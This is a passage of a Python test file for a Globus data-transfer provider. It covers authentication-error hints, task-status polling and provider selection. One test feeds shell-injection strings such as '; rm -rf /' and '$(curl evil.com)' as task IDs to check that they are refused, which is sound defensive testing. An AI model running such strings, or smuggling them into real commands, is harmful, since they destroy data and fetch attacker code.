        # The remedy names the install path setup actually uses now — the CLI
        # ships via the [hpc] extra, not a tool the user hunts down themselves.
        assert "setup.sh" in out["error"] and "globus login" in out["error"]

    @pytest.mark.integration
    def test_auth_error_emits_hint(self, monkeypatch, tmp_path):
        def fake_run(*a, **kw):
            mock = MagicMock(); mock.returncode = 1
            mock.stdout = ""
            mock.stderr = ("Globus auth failure — no valid auth tokens "
                           "found, run `globus login`")
            return mock
        monkeypatch.setattr(subprocess, "run", fake_run)
        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out
        assert "globus transfer" in out["error"]
        assert out.get("hint") == "run `globus login` to authenticate first"

    @pytest.mark.integration
    def test_a_session_that_needs_reauthentication_names_the_command(self, monkeypatch, tmp_path):
        """The collection answered PermissionDenied with `authorization_parameters` naming
        the identity domain it wants a recent login for. The first production drive hit
        exactly this with `hint: null`; the domain IS the argument of the fix."""
        def fake_run(*a, **kw):
            mock = MagicMock(); mock.returncode = 1
            mock.stdout = ""
            mock.stderr = ('{\n  "authorization_parameters": {\n    "session_message": '
                           '"Session reauthentication required (Globus Transfer)",\n'
                           '    "session_required_identities": [],\n'
                           '    "session_required_mfa": false,\n'
                           '    "session_required_single_domain": [\n      "example.edu"\n    ]\n  },\n'
                           '  "code": "PermissionDenied",\n'
                           '  "message": "Error validating login to endpoint \'Site DataMover\'"\n}')
            return mock
        monkeypatch.setattr(subprocess, "run", fake_run)
        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out and "PermissionDenied" in out["error"]
        assert out["hint"] == ("the endpoint requires a recent login with your example.edu identity — "
                               "run `globus session update example.edu` (browser), then retry")

    @pytest.mark.integration
    @pytest.mark.parametrize("call", [
        lambda p: p.remote_exists(env=_env_ssh(), abs_remote_path="/work/u/x.sif", timeout=30),
        lambda p: p.rename("/work/u/.x.sif.partial", "/work/u/x.sif", timeout=30),
        lambda p: p._task_show(_TASK_ID, timeout=30),
        lambda p: p._fetch_task_events(_TASK_ID, timeout=30),
        lambda p: p._submit_transfer(src_ep=_LOCAL_EP, src_path="/a/x.sif", dst_ep=_REMOTE_EP,
                                     dst_path="/work/u/.x.sif.partial", label="l", timeout=30),
    ], ids=["stat", "rename", "task_show", "event_list", "transfer"])
    def test_a_login_too_old_leads_every_failed_command_with_the_command_that_renews_it(
            self, monkeypatch, call):
        """The first Globus command of an upload is the no-overwrite check, not the
        submission. With a login older than the endpoint accepts it answered with the
        first 300 characters of a JSON object, which end before anything a person can
        act on: the remedy leads now, whichever command met the stale login."""
        blob = ('{\n  "authorization_parameters": {\n    "session_message": '
                '"Session reauthentication required (Globus Transfer)",\n'
                '    "session_required_identities": [],\n    "session_required_mfa": false,\n'
                '    "session_required_single_domain": [\n      "example.edu"\n    ]\n  },\n'
                '  "code": "EndpointPermissionDenied",\n  "message": "' + "m" * 900 + '"\n}')
        monkeypatch.setattr(subprocess, "run",
                            lambda *a, **kw: MagicMock(returncode=1, stdout="", stderr=blob))
        out = call(_provider())
        remedy = ("the endpoint requires a recent login with your example.edu identity — "
                  "run `globus session update example.edu` (browser), then retry")
        assert out["outcome"] == "broke" and out["hint"] == remedy, out
        assert out["error"].startswith(f"T{remedy[1:]}. `globus "), out["error"]
        assert "(rc=1): {" in out["error"], "what the CLI said still follows"

    @pytest.mark.integration
    def test_a_failure_that_is_not_the_login_leads_with_nothing(self, monkeypatch):
        monkeypatch.setattr(subprocess, "run", lambda *a, **kw: MagicMock(
            returncode=1, stdout="", stderr="GlobusAPIError: 502 Bad Gateway"))
        out = _provider().remote_exists(env=_env_ssh(), abs_remote_path="/work/u/x.sif", timeout=30)
        assert out["error"] == ("`globus stat` no-overwrite check failed (rc=1): "
                                "GlobusAPIError: 502 Bad Gateway") and "hint" not in out


# ===========================================================================
# globus_task_status — the public poll primitive. Its task_ids come from the
# SYNC path (every successful globus transfer journals one), and it is the only
# way to resolve a transfer that outlived the sync-wait cap.
# ===========================================================================

class TestTaskStatusPrimitive:
    @pytest.mark.integration
    def test_task_status_happy_path(self, monkeypatch):
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            mock.stdout = _json.dumps({
                "DATA_TYPE": "task", "task_id": _TASK_ID,
                "status": "SUCCEEDED",
                "bytes_transferred": 99999,
                "files_transferred": 3, "files_skipped": 0,
                "fatal_error": None, "type": "TRANSFER",
                "nice_status": None,
            })
            return mock
        monkeypatch.setattr(subprocess, "run", fake_run)
        env = {**_env_ssh(),
               "data_transfer": {"type": "globus",
                                  "globus": _globus_block()}}
        out = transfer_providers.globus_task_status(env, _TASK_ID)
        assert out["success"] is True
        assert out["outcome"] == "proven"
        assert out["status"] == "SUCCEEDED"
        assert out["bytes_transferred"] == 99999
        assert out["files_transferred"] == 3

    @pytest.mark.integration
    @pytest.mark.parametrize("status,expect_outcome", [
        ("FAILED",   "broke"),
        ("ACTIVE",   "loop"),
        ("INACTIVE", "loop"),
    ])
    def test_task_status_never_reports_a_non_succeeded_task_as_success(
            self, monkeypatch, status, expect_outcome):
        """The QUERY succeeding says nothing about the TASK succeeding.

        This primitive answers exactly one question — "are my bytes there?" — and
        it used to answer `success: True` + `proven` for EVERY status it could
        parse, FAILED included. That is a false green in the one place a caller
        cannot afford one: the whole reason to poll is that a transfer outlived
        the sync-wait cap, so the caller has no other evidence to fall back on.
        A FAILED task must read as broke; a still-running one as loop."""
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            mock.stdout = _json.dumps({
                "DATA_TYPE": "task", "task_id": _TASK_ID, "status": status,
                "bytes_transferred": 0, "files_transferred": 0,
                "fatal_error": ({"code": "ENDPOINT_ERROR",
                                 "description": "remote path readonly"}
                                if status == "FAILED" else None),
            })
            return mock
        monkeypatch.setattr(subprocess, "run", fake_run)
        env = {**_env_ssh(),
               "data_transfer": {"type": "globus", "globus": _globus_block()}}
        out = transfer_providers.globus_task_status(env, _TASK_ID)
        assert out["success"] is False, \
            f"a {status} task must never report success=True"
        assert out["outcome"] == expect_outcome, out
        assert out["status"] == status
        if status == "FAILED":
            assert "readonly" in out["error"]

    @pytest.mark.integration
    @pytest.mark.parametrize("bad_task_id", [
        "not-a-uuid",
        "; rm -rf /",
        "$(curl evil.com)",
        "27155-aaa",
        "",
        "33333333-3333-3333-3333-333333333333; ls",
        "33333333-3333-3333-3333-333333333333\n",
    ])
    def test_task_status_refuses_bad_uuid(self, monkeypatch, bad_task_id):
        # Bad task_id must be refused BEFORE any subprocess — defense
        # against smuggling a metacharacter into the globus CLI argv.
        called = []
        monkeypatch.setattr(subprocess, "run",
                            lambda *a, **kw: called.append(a) or MagicMock())
        env = {**_env_ssh(),
               "data_transfer": {"type": "globus",
                                  "globus": _globus_block()}}
        out = transfer_providers.globus_task_status(env, bad_task_id)
        assert "error" in out
        assert "canonical UUID" in out["error"]
        assert called == []

    @pytest.mark.integration
    def test_task_status_refuses_non_globus_env(self):
        # An env without data_transfer.type=globus has no Globus tasks
        # to poll. Surface clearly rather than running globus blindly.
        env_scp = {**_env_ssh()}  # no data_transfer block
        out = transfer_providers.globus_task_status(env_scp, _TASK_ID)
        assert "error" in out
        assert "globus" in out["error"].lower()


# ===========================================================================
# Factory dispatch — ensures the YAML wires to the right provider
# ===========================================================================

class TestFactoryDispatch:
    @pytest.mark.integration
    def test_globus_env_returns_globus_provider(self):
        env = {**_env_ssh(),
               "data_transfer": {"type": "globus",
                                  "globus": _globus_block()}}
        p = transfer_providers.get_transfer_provider(env)
        assert isinstance(p, transfer_providers.GlobusProvider)
        assert p._local_ep == _LOCAL_EP
        assert p._remote_ep == _REMOTE_EP

    @pytest.mark.integration
    def test_scp_env_returns_scp_provider(self):
        env = _env_ssh()  # no data_transfer → default
        p = transfer_providers.get_transfer_provider(env)
        assert isinstance(p, transfer_providers.ScpHeadNodeProvider)

    @pytest.mark.integration
    def test_local_env_returns_none(self):
        p = transfer_providers.get_transfer_provider({"name": "x", "type": "local"})
        assert p is None
